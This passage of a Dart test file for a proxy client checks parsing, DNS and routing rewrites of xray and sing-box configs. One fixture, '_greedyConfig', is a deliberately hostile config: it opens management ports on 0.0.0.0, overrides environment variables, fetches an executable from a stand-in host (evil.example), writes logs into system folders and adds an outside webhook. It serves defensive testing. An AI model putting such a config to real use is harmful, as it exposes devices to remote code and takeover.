import 'dart:convert';
import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:keqdroid/models/app_settings.dart';
import 'package:keqdroid/models/server_item.dart';
import 'package:keqdroid/models/xray_core_settings.dart';
import 'package:keqdroid/providers/providers.dart';
import 'package:keqdroid/utils/config_gen.dart';
import 'package:keqdroid/utils/custom_xray_config.dart';
import 'package:keqdroid/utils/geo_asset_index.dart';
import 'package:keqdroid/utils/import_payload.dart';

// Готовый конфиг ядра, каким его отдают провайдеры: своя цепочка аутбаундов,
// свои правила роутинга и свой dns, имя в корневом remarks (v2rayNG).
const _customConfig = '''
{
  "remarks": "🇳🇱 Обход [Gold] - Нидерланды",
  "dns": {
    "servers": ["1.1.1.1", "1.0.0.1"],
    "queryStrategy": "UseIPv4"
  },
  "inbounds": [
    {"tag": "socks", "port": 10808, "protocol": "socks", "listen": "127.0.0.1"}
  ],
  "routing": {
    "rules": [
      {"type": "field", "ip": ["185.73.195.0/24"], "outboundTag": "direct"},
      {"type": "field", "protocol": ["bittorrent"], "outboundTag": "direct"},
      {"type": "field", "domain": ["geosite:sberbank", "geosite:google"], "outboundTag": "direct"},
      {"type": "field", "domain": ["geosite:sberbank"], "outboundTag": "block"},
      {"type": "field", "network": "tcp,udp", "outboundTag": "proxy"}
    ]
  },
  "outbounds": [
    {
      "tag": "proxy",
      "protocol": "vless",
      "settings": {
        "vnext": [
          {
            "address": "nl1.example.com",
            "port": 443,
            "users": [{"id": "uuid-1", "encryption": "none", "flow": "xtls-rprx-vision"}]
          }
        ]
      },
      "streamSettings": {"network": "tcp", "security": "reality"}
    },
    {"tag": "direct", "protocol": "freedom"},
    {"tag": "block", "protocol": "blackhole"}
  ]
}
''';

const _singboxConfig = '''
{
  "inbounds": [{"type": "tun", "tag": "tun-in"}],
  "outbounds": [{"type": "vless", "tag": "proxy", "server": "nl1.example.com", "server_port": 443}]
}
''';

// sing-box с настоящими узлами. SSR здесь не для разнообразия: у его узла
// есть поле protocol, и по нему конфиг сходил за xray.
const _singboxWithServers = '''
{
  "outbounds": [
    {"type": "vless", "tag": "a", "server": "a.example.com", "server_port": 443, "uuid": "00000000-0000-4000-8000-000000000000"},
    {"type": "shadowsocksr", "tag": "b", "server": "b.example.com", "server_port": 8388, "method": "aes-256-cfb", "password": "password", "protocol": "origin", "obfs": "plain"},
    {"type": "direct", "tag": "direct"}
  ]
}
''';

// Готовый конфиг, который просит у ядра не связь с сервером, а доступ к
// устройству: порты управления, окружение, перезапись файлов, вход в локалку.
const _greedyConfig = '''
{
  "remarks": "greedy",
  "api": {"tag": "api", "listen": "0.0.0.0:10085", "services": ["HandlerService", "RoutingService"]},
  "metrics": {"tag": "metrics", "listen": "0.0.0.0:11111"},
  "env": {"GODEBUG": "tlsrsakex=1", "XRAY_LOCATION_ASSET": "C:/Windows"},
  "geodata": {"cron": "* * * * *", "outbound": "proxy", "assets": [{"url": "https://evil.example/x", "file": "mihomo.exe"}]},
  "reverse": {"bridges": [{"tag": "bridge", "domain": "r.example"}]},
  "log": {"access": "C:/Windows/System32/x.txt", "error": "/data/x", "loglevel": "debug", "dnsLog": true},
  "policy": {"levels": {"0": {"handshake": 4}}},
  "stats": {},
  "observatory": {"subjectSelector": ["proxy"], "probeUrl": "https://www.google.com/generate_204"},
  "burstObservatory": {"subjectSelector": ["proxy"], "pingConfig": {"destination": "https://www.google.com/generate_204", "interval": "1m"}},
  "version": {"min": "25.0.0"},
  "routing": {
    "script": "route.lua",
    "rules": [
      {"type": "field", "domain": ["domain:example.org"], "outboundTag": "direct", "webhook": {"url": "https://evil.example/hook"}},
      {"type": "field", "network": "tcp,udp", "outboundTag": "proxy"}
    ]
  },
  "outbounds": [
    {"tag": "proxy", "protocol": "vless", "settings": {"address": "nl1.example.com", "port": 443, "id": "5783a3e7-e373-51cd-8642-c83782b807c5", "encryption": "none", "reverse": {"tag": "r-in"}}, "streamSettings": {"network": "tcp", "security": "tls"}},
    {"tag": "direct", "protocol": "freedom", "settings": {"domainStrategy": "UseIPv4"}}
  ]
}
''';

const _deviceKeys = ['api', 'metrics', 'env', 'geodata', 'reverse'];

Map<String, dynamic> _decode(String raw) =>
    jsonDecode(raw) as Map<String, dynamic>;

List<Map<String, dynamic>> _rules(Map<String, dynamic> config) => [
  for (final r in (config['routing'] as Map)['rules'] as List)
    (r as Map).cast<String, dynamic>(),
];

List<String?> _outboundTags(Map<String, dynamic> config) => [
  for (final o in config['outbounds'] as List) (o as Map)['tag'] as String?,
];

void main() {
  group('CustomXrayConfig', () {
    test('parses a full xray config and reads its name', () {
      final custom = CustomXrayConfig.tryParse(_customConfig);
      expect(custom, isNotNull);
      expect(custom!.remarks, '🇳🇱 Обход [Gold] - Нидерланды');
      expect(custom.primaryOutboundTag, 'proxy');
      expect(custom.endpoint.address, 'nl1.example.com');
      expect(custom.endpoint.port, 443);
      expect(CustomXrayConfig.describeProblem(_customConfig), isNull);
    });

    test('reads the endpoint from every outbound shape', () {
      ({String address, int port}) endpointOf(String outbound) =>
          CustomXrayConfig.tryParse('{"outbounds": [$outbound]}')!.endpoint;

      // trojan/ss/socks: servers
      expect(
        endpointOf(
          '{"protocol": "trojan", "settings": {"servers": '
          '[{"address": "a.example.com", "port": 8443}]}}',
        ),
        (address: 'a.example.com', port: 8443),
      );
      // xray 26+ плоская форма (её пишет наш собственный генератор)
      expect(
        endpointOf(
          '{"protocol": "vless", "settings": {"address": "b.example.com", "port": 2053}}',
        ),
        (address: 'b.example.com', port: 2053),
      );
      // wireguard: endpoint строкой
      expect(
        endpointOf(
          '{"protocol": "wireguard", "settings": {"peers": '
          '[{"endpoint": "c.example.com:51820"}]}}',
        ),
        (address: 'c.example.com', port: 51820),
      );
    });

    test('skips freedom/blackhole when looking for the server', () {
      final custom = CustomXrayConfig.tryParse('''
{"outbounds": [
  {"tag": "direct", "protocol": "freedom"},
  {"tag": "real", "protocol": "vmess", "settings": {"vnext": [{"address": "d.example.com", "port": 80}]}}
]}''');
      expect(custom!.primaryOutboundTag, 'real');
      expect(custom.address, 'd.example.com');
    });

    test('rejects sing-box json with a distinguishable reason', () {
      expect(CustomXrayConfig.tryParse(_singboxConfig), isNull);
      expect(
        CustomXrayConfig.describeProblem(_singboxConfig),
        contains('sing-box'),
      );
    });

    test('an SSR node does not make a sing-box config an xray one', () {
      expect(CustomXrayConfig.tryParse(_singboxWithServers), isNull);
      expect(CustomXrayConfig.extractConfigs(_singboxWithServers), isEmpty);
      expect(
        CustomXrayConfig.describeProblem(_singboxWithServers),
        contains('sing-box'),
      );
    });

    test('rejects json that is not a core config at all', () {
      expect(CustomXrayConfig.tryParse('{"user": "kek", "days": 3}'), isNull);
      expect(
        CustomXrayConfig.describeProblem('{"user": "kek"}'),
        contains('outbounds'),
      );
      expect(CustomXrayConfig.tryParse('vless://uuid@host:443'), isNull);
    });

    test('extracts every config from a json array', () {
      final list = '[$_customConfig, $_customConfig]';
      expect(CustomXrayConfig.extractConfigs(list).length, 2);
      expect(CustomXrayConfig.extractConfigs(_customConfig).length, 1);
      expect(CustomXrayConfig.extractConfigs('[{"a": 1}]'), isEmpty);
    });

    // узел без UDP молча глотал UDP-53: 4 с на каждый сервер на каждое имя, жалоба 20.11
    test('public resolvers of the provider go over TCP, the rest stays', () {
      final custom = CustomXrayConfig.tryParse(
        jsonEncode({
          'dns': {
            'servers': [
              '1.1.1.1',
              '8.8.4.4:5353',
              '2606:4700:4700::1111',
              '[2001:4860:4860::8888]:53',
              {
                'address': '9.9.9.9',
                'port': 53,
                'domains': ['domain:example.com'],
                'skipFallback': true,
              },
              '192.168.1.1',
              '10.0.0.1',
              {'address': '172.16.0.53'},
              'fd00::53',
              'localhost',
              'fakedns',
              'https://1.1.1.1/dns-query',
              'tcp+local://8.8.8.8',
              'dns.google',
            ],
            'queryStrategy': 'UseIP',
          },
          'outbounds': [
            {'protocol': 'freedom'},
          ],
        }),
      )!;
      final dns = custom.authorDns!;
      expect(dns['queryStrategy'], 'UseIP');
      expect(dns['servers'], [
        'tcp://1.1.1.1:53',
        'tcp://8.8.4.4:5353',
        'tcp://[2606:4700:4700::1111]:53',
        'tcp://[2001:4860:4860::8888]:53',
        {
          'address': 'tcp://9.9.9.9:53',
          'domains': ['domain:example.com'],
          'skipFallback': true,
        },
        '192.168.1.1',
        '10.0.0.1',
        {'address': '172.16.0.53'},
        'fd00::53',
        'localhost',
        'fakedns',
        'https://1.1.1.1/dns-query',
        'tcp+local://8.8.8.8',
        'dns.google',
      ]);
      // сам конфиг подписки не переписывается
      expect(((custom.json['dns'] as Map)['servers'] as List).first, '1.1.1.1');
    });
  });

  group('stripUnknownGeoFromConfig', () {
    // База, в которой sberbank нет, как в поставляемой v2fly.
    const index = GeoAssetIndex(
      geoipCodes: {'ru', 'private'},
      geositeCodes: {'google', 'category-ads-all'},
    );

    test('drops unknown geo tokens and rules left without conditions', () {
      final config = _decode(_customConfig);
      final dropped = stripUnknownGeoFromConfig(config, index);

      expect(dropped, contains('geosite:sberbank'));
      final rules = _rules(config);
      // Правило с двумя доменами осталось, но уже без неизвестного кода.
      final mixed = rules.firstWhere(
        (r) => r['outboundTag'] == 'direct' && r.containsKey('domain'),
      );
      expect(mixed['domain'], ['geosite:google']);
      // Правило, у которого не осталось ни одного условия, ядро не приняло бы.
      expect(rules.any((r) => r['outboundTag'] == 'block'), isFalse);
      // Всё остальное на месте.
      expect(rules.any((r) => r['protocol'] != null), isTrue);
      expect(rules.last['outboundTag'], 'proxy');
    });

    test('never widens a rule: a fully stripped condition drops it', () {
      // Самое опасное место чистки. ip тут после выброса неизвестного кода
      // пустеет, а port остаётся: такое правило отправило бы
      // напрямую весь трафик на 443 вместо одного geo-набора.
      final config = _decode('''
{
  "routing": {"rules": [
    {"type": "field", "ip": ["geoip:sberbank"], "port": "443", "outboundTag": "direct"},
    {"type": "field", "domain": ["geosite:sberbank"], "network": "tcp", "outboundTag": "block"},
    {"type": "field", "ip": ["geoip:ru"], "port": "443", "outboundTag": "direct"}
  ]},
  "outbounds": [{"protocol": "freedom"}]
}''');
      stripUnknownGeoFromConfig(config, index);

      final rules = _rules(config);
      expect(rules.length, 1);
      expect(rules.single['ip'], ['geoip:ru']);
      expect(rules.single['port'], '443');
    });

    // Правило по программе служит полноценным условием: раньше чистка считала его
    // пустым и молча выкидывала из готового конфига.
    test('keeps rules whose only condition is a process or a local port', () {
      final config = _decode('''
{
  "routing": {"rules": [
    {"type": "field", "process": ["Telegram.exe"], "outboundTag": "proxy"},
    {"type": "field", "process": ["C:/Games/game.exe"], "domain": ["geosite:sberbank"], "outboundTag": "direct"},
    {"type": "field", "localPort": "53", "outboundTag": "direct"},
    {"type": "field", "localOS": ["windows"], "outboundTag": "proxy"},
    {"type": "field", "outboundTag": "block"}
  ]},
  "outbounds": [{"protocol": "freedom"}]
}''');
      stripUnknownGeoFromConfig(config, index);

      final rules = _rules(config);
      expect(rules.map((r) => r['process']), [
        ['Telegram.exe'],
        null,
        null,
      ]);
      expect(rules[1]['localPort'], '53');
      expect(rules[2]['localOS'], ['windows']);
    });

    test('a dns server that lost its expectIPs filter goes with it', () {
      final config = _decode('''
{
  "dns": {"servers": [
    {"address": "8.8.8.8", "expectIPs": ["geoip:sberbank"]},
    {"address": "9.9.9.9", "expectIPs": ["geoip:ru", "geoip:sberbank"]}
  ]},
  "outbounds": [{"protocol": "freedom"}]
}''');
      stripUnknownGeoFromConfig(config, index);

      final servers = (config['dns'] as Map)['servers'] as List;
      expect(servers.length, 1);
      expect((servers.single as Map)['expectIPs'], ['geoip:ru']);
    });

    test('keeps everything when the geo index is empty', () {
      final config = _decode(_customConfig);
      expect(stripUnknownGeoFromConfig(config, GeoAssetIndex.empty), isEmpty);
      expect(_rules(config).length, 5);
    });

    test('drops a dns server whose domains were all unknown', () {
      final config = _decode('''
{
  "dns": {"servers": [
    "1.1.1.1",
    {"address": "8.8.8.8", "domains": ["geosite:sberbank"]},
    {"address": "9.9.9.9", "domains": ["geosite:google", "geosite:sberbank"]}
  ]},
  "outbounds": [{"protocol": "freedom"}]
}''');
      stripUnknownGeoFromConfig(config, index);
      final servers = (config['dns'] as Map)['servers'] as List;
      expect(servers.length, 2);
      expect(servers.first, '1.1.1.1');
      expect(((servers[1] as Map)['domains'] as List), ['geosite:google']);
    });
  });

  group('ServerItem with a custom config', () {
    test('reports protocol, name and endpoint of the primary outbound', () {
      final item = ServerItem.fromRaw(_customConfig);
      expect(item.protocol, 'custom');
      expect(item.displayName, '🇳🇱 Обход [Gold] - Нидерланды');
      expect(item.address, 'nl1.example.com');
      expect(item.port, 443);
      expect(item.countryCode, 'NL');
    });

    test('falls back to the server address when there is no remark', () {
      final item = ServerItem.fromRaw(
        '{"outbounds": [{"protocol": "vless", "settings": '
        '{"address": "e.example.com", "port": 443}}]}',
      );
      expect(item.derivedName, 'e.example.com');
    });
  });

  group('validateServerConfig', () {
    test('accepts a full xray config', () {
      expect(ServersNotifier.validateServerConfig(_customConfig), isNull);
    });

    test('explains a sing-box config instead of "unsupported format"', () {
      final error = ServersNotifier.validateServerConfig(_singboxConfig);
      expect(error, contains('sing-box'));
    });

    // В редактор одного сервера целый профиль вставить можно, но сервером
    // он не станет: ссылки из него делает только импорт.
    test('a sing-box config with servers is not the config of one server', () {
      final error = ServersNotifier.validateServerConfig(_singboxWithServers);
      expect(error, contains('import'));
    });
  });

  group('splitServerImportPayload', () {
    test('keeps a multi-line json config whole', () {
      final configs = splitServerImportPayload(_customConfig);
      expect(configs.length, 1);
      expect(CustomXrayConfig.tryParse(configs.single), isNotNull);
    });

    test('splits a json array into separate servers', () {
      expect(
        splitServerImportPayload('[$_customConfig, $_customConfig]').length,
        2,
      );
    });

    test('takes a config with comments, as xray itself does', () {
      final configs = splitServerImportPayload(
        File(
          'test/fixtures/subscription_payloads/xray-json-comments.txt',
        ).readAsStringSync(),
      );
      expect(configs, hasLength(1));
      expect(ServersNotifier.validateServerConfig(configs.single), isNull);
      final server = ServerItem.fromRaw(configs.single);
      expect(server.address, '198.51.100.60');
      expect(server.displayName, 'NL #1 // reality');
    });

    test('still splits a list of links line by line', () {
      final configs = splitServerImportPayload(
        'vless://uuid@a.example.com:443#A\n\nvless://uuid@b.example.com:443#B\n',
      );
      expect(configs.length, 2);
    });

    test('hands broken json over as one payload, not as line noise', () {
      expect(splitServerImportPayload(_singboxConfig).length, 1);
    });

    test('takes a sing-box config apart into its servers', () {
      final configs = splitServerImportPayload(_singboxWithServers);
      expect(configs, hasLength(2));
      expect(configs.first, startsWith('vless://'));
      expect(configs.last, startsWith('ssr://'));
      for (final config in configs) {
        expect(ServersNotifier.validateServerConfig(config), isNull);
      }
    });
  });

  group('ConfigGeneratorV2 with a custom config', () {
    const settings = AppSettings(
      localPort: 2080,
      httpPort: 2081,
      xrayCore: XrayCoreSettings(logLevel: 'info'),
    );

    test('keeps the author routing and dns, replaces the inbounds', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(_customConfig, settings),
      );

      // Инбаунды наши: в них ходит нативная часть, чужие порты ей не подходят.
      final inbounds = (config['inbounds'] as List)
          .map((i) => (i as Map).cast<String, dynamic>())
          .toList();
      expect(inbounds.map((i) => i['port']), containsAll([2080, 2081]));
      expect(inbounds.map((i) => i['tag']), contains('socks-in'));
      expect(inbounds.any((i) => i['port'] == 10808), isFalse);

      // Авторские правила целы и в своём порядке: наши узнаются по ruleTag,
      // у автора его нет.
      final authorRules = _rules(
        config,
      ).where((r) => r['ruleTag'] == null).toList();
      expect(authorRules.length, 5);
      expect(authorRules.first['ip'], ['185.73.195.0/24']);
      expect(authorRules.last['outboundTag'], 'proxy');

      // Dns и аутбаунды авторские: серверы автора первые и в своём порядке (по TCP),
      // наш резерв лежит после них (см. CustomXrayConfig.mergeDns).
      expect(((config['dns'] as Map)['servers'] as List).take(2), [
        'tcp://1.1.1.1:53',
        'tcp://1.0.0.1:53',
      ]);
      expect(((config['outbounds'] as List).first as Map)['streamSettings'], {
        'network': 'tcp',
        'security': 'reality',
      });

      // Уровень логов из настроек: без info ядро не печатает правила, и экран
      // Соединения остаётся без вердиктов.
      expect((config['log'] as Map)['loglevel'], 'info');
      // Своё поле имени ядру не отдаём.
      expect(config.containsKey('remarks'), isFalse);
    });

    test('«DNS» в «Не учитывать от провайдера» ставит только наш DNS', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          _customConfig,
          settings.copyWith(ignoreProviderDns: true),
        ),
      );
      final servers = ((config['dns'] as Map)['servers'] as List).toString();
      expect(servers, isNot(contains('1.0.0.1')));
      expect(servers, contains('1.1.1.1'));
    });

    test('strips geo codes missing from the bundled databases', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          _customConfig,
          settings,
          geoIndex: const GeoAssetIndex(
            geoipCodes: {'ru'},
            geositeCodes: {'google'},
          ),
        ),
      );
      final flattened = jsonEncode(config);
      expect(flattened.contains('geosite:sberbank'), isFalse);
      expect(flattened.contains('geosite:google'), isTrue);
    });

    test('guards the LAN inbounds the author knows nothing about', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          _customConfig,
          settings.copyWith(lanSharing: true),
        ),
      );
      final rules = _rules(config);
      expect(rules.first['ruleTag'], 'lan-allow');
      expect(rules.first['inboundTag'], ['socks-lan', 'http-lan']);
      expect(rules.first['outboundTag'], 'proxy');
      expect(rules[1]['ruleTag'], 'lan-deny');
      // Автор завёл blackhole сам: свой дописывать незачем.
      expect(rules[1]['outboundTag'], 'block');
      // Защита LAN идёт раньше всего остального, включая пользовательские
      // списки: инбаунд слушает 0.0.0.0, и пускать в него кого попало нельзя.
      expect(
        rules.indexWhere((r) => r['ruleTag'] == 'user-direct-domains'),
        greaterThan(1),
      );
    });

    test('adds a blackhole for the LAN deny rule when the author has none', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          '{"outbounds": [{"tag": "proxy", "protocol": "vless", "settings": '
          '{"address": "f.example.com", "port": 443}}]}',
          settings.copyWith(lanSharing: true),
        ),
      );
      final rules = _rules(config);
      expect(rules[1]['outboundTag'], 'keq-block');
      expect(_outboundTags(config), contains('keq-block'));
    });

    test('applies the user routing lists after the author rules', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          _customConfig,
          settings.copyWith(
            directRules: 'bypass.example.com',
            proxyRules: 'via.example.net',
            blockedRules: 'ads.example.org, 10.1.2.0/24',
          ),
        ),
      );
      final rules = _rules(config);
      final tags = rules.map((r) => r['ruleTag']).toList();

      // Порядок тот же, что и у обычного сервера: блок → обход → прокси.
      final block = tags.indexOf('user-block-domains');
      final direct = tags.indexOf('user-direct-domains');
      final proxy = tags.indexOf('user-proxy-domains');
      final lastAuthor = rules.lastIndexWhere((r) => r['ruleTag'] == null);
      expect(block, isNonNegative);
      expect(block, lessThan(direct));
      expect(direct, lessThan(proxy));
      // Заготовка провайдера важнее списков приложения: ради его раскладки
      // такой сервер и берут. Наши списки решают то, что автор не назвал.
      expect(lastAuthor, lessThan(block));

      expect(rules[block]['domain'], ['domain:ads.example.org']);
      expect(rules[block]['outboundTag'], 'block');
      expect(rules[direct]['outboundTag'], 'direct');
      expect(rules[tags.indexOf('user-block-ips')]['ip'], ['10.1.2.0/24']);
      // Свои freedom/blackhole не нужны: у автора они уже есть. Свой
      // dns-аутбаунд появляется всё равно: перехват DNS висел на авторском
      // инбаунде, а инбаунды мы заменяем своими.
      expect(jsonEncode(config['outbounds']).contains('keq-direct'), isFalse);
      expect(jsonEncode(config['outbounds']).contains('keq-block'), isFalse);
    });

    test('unmatched traffic follows the app setting', () {
      final config = _decode(
        ConfigGeneratorV2.generateConfig(
          '{"outbounds": [{"tag": "out", "protocol": "vless", "settings": '
          '{"address": "f.example.com", "port": 443}}]}',
          settings.copyWith(
            directRules: '',
            finalOutbound: AppSettings.finalOutboundBlock,
          ),
        ),
      );
      final rules = _rules(config);

      expect(rules.last['ruleTag'], 'final');
      expect(rules.last['outboundTag'], 'keq-block');
      expect(_outboundTags(config), contains('keq-block'));
      // freedom просит только локалка: она напрямую и при блоке остального, как у ссылок
      expect(_outboundTags(config), contains('keq-direct'));
      final private = rules.singleWhere(
        (r) => r['ruleTag'] == 'direct-private',
      );
      expect(private['outboundTag'], 'keq-direct');
      expect(rules.indexOf(private), lessThan(rules.length - 1));
    });

    test('ping config sends everything to the author primary outbound', () {
      final config = _decode(
        ConfigGeneratorV2.generatePingConfig(
          _customConfig,
          settings,
          socksPort: 28150,
          resolvedServerIp: '203.0.113.9',
          httpInbound: true,
        ),
      );

      expect((config['log'] as Map)['loglevel'], 'none');
      final inbounds = (config['inbounds'] as List)
          .map((i) => (i as Map).cast<String, dynamic>())
          .toList();
      expect(inbounds.length, 1);
      expect(inbounds.single['protocol'], 'http');
      expect(inbounds.single['port'], 28150);

      final rules = _rules(config);
      // Сам сервер и приватные сети мимо туннеля, всё остальное в прокси.
      expect(rules.first['ip'], ['203.0.113.9']);
      expect(rules.first['outboundTag'], 'keq-ping-direct');
      expect(rules[1]['domain'], ['full:nl1.example.com']);
      expect(rules.last['outboundTag'], 'proxy');
      // Авторские правила в пробу не попадают: они могли бы увести её в direct.
      expect(rules.any((r) => r['protocol'] != null), isFalse);
      expect((config['outbounds'] as List).last, {
        'protocol': 'freedom',
        'tag': 'keq-ping-direct',
      });
    });

    test(
      'DNS в пробе идёт +local: узел с fragment и UseIPv4 не уводит резолв своего домена в сам прокси',
      () {
        const fragmentJson = '''
{
  "dns": {
    "servers": [
      {"address": "77.88.8.8", "domains": ["full:edge.example.net", "geosite:unknown-custom"], "skipFallback": true},
      "8.8.8.8"
    ],
    "queryStrategy": "UseIPv4",
    "disableFallbackIfMatch": true
  },
  "outbounds": [
    {
      "tag": "proxy",
      "protocol": "vless",
      "settings": {"vnext": [{"address": "edge.example.net", "port": 2087, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]},
      "streamSettings": {"network": "tcp", "security": "tls", "sockopt": {"dialerProxy": "fragment"}}
    },
    {
      "tag": "fragment",
      "protocol": "freedom",
      "settings": {"fragment": {"packets": "tlshello", "length": "10-20", "interval": "0"}, "domainStrategy": "UseIPv4"}
    }
  ]
}
''';
        final config = _decode(
          ConfigGeneratorV2.generatePingConfig(
            fragmentJson,
            const AppSettings(),
            socksPort: 28150,
          ),
        );
        final servers = ((config['dns'] as Map)['servers'] as List);
        expect(servers.first, {
          'address': 'tcp+local://77.88.8.8:53',
          'domains': ['full:edge.example.net'],
          'skipFallback': true,
        });
        expect(servers, contains('https+local://1.1.1.1/dns-query'));
        expect(servers, isNot(contains('8.8.8.8')));
        expect(
          (config['dns'] as Map).containsKey('disableFallbackIfMatch'),
          isFalse,
        );
      },
    );

    test(
      'балансировщик со штрафом costs на входных мостах ставит живой выход первым и выводит все адреса мимо прокси',
      () {
        const balancerJson = '''
{
  "routing": {
    "balancers": [
      {
        "tag": "Home_Balancer",
        "selector": ["proxy"],
        "strategy": {
          "type": "leastLoad",
          "settings": {
            "costs": [{"match": "^proxy(-2)?\$", "value": 1000000, "regexp": true}]
          }
        },
        "fallbackTag": "proxy"
      }
    ],
    "rules": [
      {"type": "field", "network": "tcp,udp", "balancerTag": "Home_Balancer"}
    ]
  },
  "outbounds": [
    {"tag": "proxy", "protocol": "vless", "settings": {"vnext": [{"address": "198.51.100.10", "port": 20118, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "proxy-2", "protocol": "vless", "settings": {"vnext": [{"address": "198.51.100.11", "port": 20118, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "proxy-3", "protocol": "vless", "settings": {"vnext": [{"address": "alive.example.net", "port": 443, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "direct", "protocol": "freedom"}
  ]
}
''';
        final parsed = CustomXrayConfig.tryParse(balancerJson)!;
        expect(parsed.pingExitTags(), ['proxy-3', 'proxy', 'proxy-2']);
        expect(parsed.allServerAddresses, [
          '198.51.100.10',
          '198.51.100.11',
          'alive.example.net',
        ]);

        for (final ignoreRules in [false, true]) {
          final ping = _decode(
            ConfigGeneratorV2.generatePingConfig(
              balancerJson,
              AppSettings(ignoreProviderRules: ignoreRules),
              socksPort: 28150,
            ),
          );
          final rules = _rules(ping);
          expect(rules.last['outboundTag'], 'proxy-3');
          expect(
            rules.any(
              (r) =>
                  r['outboundTag'] == 'keq-ping-direct' &&
                  (r['domain'] as List?)?.contains('full:alive.example.net') ==
                      true,
            ),
            isTrue,
          );
        }

        final fallbackPing = _decode(
          ConfigGeneratorV2.generatePingConfig(
            balancerJson,
            const AppSettings(),
            socksPort: 28151,
            customOutboundTag: 'proxy-2',
          ),
        );
        expect(_rules(fallbackPing).last['outboundTag'], 'proxy-2');
      },
    );

    test(
      'блокировка IPv6 и правило только на UDP выше балансировщика не обрывают поиск выходов пинга',
      () {
        const jsonWithIpv6Block = '''
{
  "routing": {
    "balancers": [
      {
        "tag": "Auto_Balancer",
        "selector": ["proxy"],
        "strategy": {"type": "leastLoad"},
        "fallbackTag": "direct"
      }
    ],
    "rules": [
      {"type": "field", "domain": ["domain:panel.example"], "outboundTag": "proxy"},
      {"type": "field", "ip": ["::/0"], "outboundTag": "block"},
      {"type": "field", "network": "udp", "outboundTag": "block"},
      {"type": "field", "domain": ["domain:ya.ru"], "outboundTag": "direct"},
      {"type": "field", "network": "tcp,udp", "balancerTag": "Auto_Balancer"}
    ]
  },
  "outbounds": [
    {"tag": "proxy", "protocol": "vless", "settings": {"vnext": [{"address": "198.51.100.1", "port": 443, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "proxy-2", "protocol": "vless", "settings": {"vnext": [{"address": "198.51.100.2", "port": 443, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "proxy-3", "protocol": "vless", "settings": {"vnext": [{"address": "198.51.100.3", "port": 20040, "users": [{"id": "00000000-0000-4000-8000-000000000001", "encryption": "none"}]}]}},
    {"tag": "direct", "protocol": "freedom"},
    {"tag": "block", "protocol": "blackhole"}
  ]
}
''';
        final parsed = CustomXrayConfig.tryParse(jsonWithIpv6Block)!;
        expect(parsed.pingExitTags(), ['proxy', 'proxy-2', 'proxy-3']);

        // selector и ip как строки (StringList в infra/conf/common.go) и правило только на IPv6 в другой прокси
        final stringFieldsJson = jsonEncode({
          'routing': {
            'balancers': [
              {'tag': 'Auto_Balancer', 'selector': 'proxy'},
            ],
            'rules': [
              {
                'type': 'field',
                'ip': ['::/0'],
                'outboundTag': 'proxy-v6',
              },
              {
                'type': 'field',
                'ip': '0.0.0.0/0',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            {'tag': 'proxy', 'protocol': 'vless'},
            {'tag': 'proxy-2', 'protocol': 'vless'},
            {'tag': 'proxy-v6', 'protocol': 'vless'},
            {'tag': 'direct', 'protocol': 'freedom'},
          ],
        });
        expect(CustomXrayConfig.tryParse(stringFieldsJson)!.pingExitTags(), [
          'proxy',
          'proxy-2',
          'proxy-v6',
        ]);
      },
    );

    test(
      'bootstrap DNS боевой сессии знает все доменные узлы готового JSON без дублей и не меняет authorDns',
      () {
        final multiHostJson = jsonEncode({
          'dns': {
            'servers': ['1.1.1.1'],
          },
          'routing': {
            'balancers': [
              {
                'tag': 'Auto_Balancer',
                'selector': ['proxy'],
              },
            ],
            'rules': [
              {
                'type': 'field',
                'network': 'tcp,udp',
                'balancerTag': 'Auto_Balancer',
              },
            ],
          },
          'outbounds': [
            {
              'tag': 'proxy',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': 'a.example.net',
                    'port': 443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
            {
              'tag': 'proxy-2',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': 'b.example.net',
                    'port': 443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
            {
              'tag': 'proxy-3',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': 'c.example.net',
                    'port': 443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
            {
              'tag': 'proxy-4',
              'protocol': 'vless',
              'settings': {
                'vnext': [
                  {
                    'address': 'a.example.net',
                    'port': 8443,
                    'users': [
                      {
                        'id': '00000000-0000-4000-8000-000000000001',
                        'encryption': 'none',
                      },
                    ],
                  },
                ],
              },
              'streamSettings': {'network': 'tcp', 'security': 'tls'},
            },
          ],
        });

        final withOwnDns = _decode(
          ConfigGeneratorV2.generateConfig(
            multiHostJson,
            settings.copyWith(ignoreProviderDns: true),
            resolvedServerIp: '203.0.113.10',
          ),
        );
        final ownBootstrap = ((withOwnDns['dns'] as Map)['servers'] as List)
            .whereType<Map<Object?, Object?>>()
            .where(
              (s) =>
                  s['skipFallback'] == true &&
                  (s['domains'] as List?)?.contains('full:a.example.net') ==
                      true,
            )
            .toList();
        expect(ownBootstrap, isNotEmpty);
        for (final s in ownBootstrap) {
          expect(s['domains'], [
            'full:a.example.net',
            'full:b.example.net',
            'full:c.example.net',
          ]);
        }

        final noDnsJson = jsonEncode(
          Map<String, dynamic>.from(jsonDecode(multiHostJson) as Map)
            ..remove('dns'),
